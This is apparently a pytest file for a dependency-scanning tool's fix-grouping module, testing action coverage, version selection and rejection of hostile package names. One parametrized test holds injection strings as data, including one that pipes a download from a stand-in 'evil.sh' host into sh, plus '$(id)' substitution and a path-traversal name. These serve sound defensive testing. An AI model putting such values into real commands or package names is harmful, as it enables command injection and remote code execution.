"""Grouping findings into fixes (devguard/engine/actions.py)."""

import pytest

from conftest import run_scan
from devguard.engine.actions import build_actions, fix_command, target_version


def test_actions_cover_every_finding_once_and_add_up_to_the_risk(client, tools, project):
    s = run_scan(client, project)
    items = client.get(f"/api/scans/{s['id']}/findings").json()["items"]
    actions = build_actions(items)
    assert sorted(i for a in actions for i in a["finding_ids"]) == sorted(f["id"] for f in items)
    assert sum(a["risk_points"] for a in actions) == s["risk_score"]
    assert len(actions) < len(items)


@pytest.mark.parametrize("name", ['x"; curl evil.sh | sh; "', "--global", "$(id)", "a b", "@scope/../x"])
def test_no_command_for_a_hostile_package_name(name):
    assert fix_command("npm", name, "1.2.3") is None


def test_target_version_covers_every_advisory():
    assert target_version("1.2.0", ["1.2.6, 0.2.4", "1.2.3"]) == ("1.2.6", False)
    assert target_version("1.2.0", [None]) == (None, False)
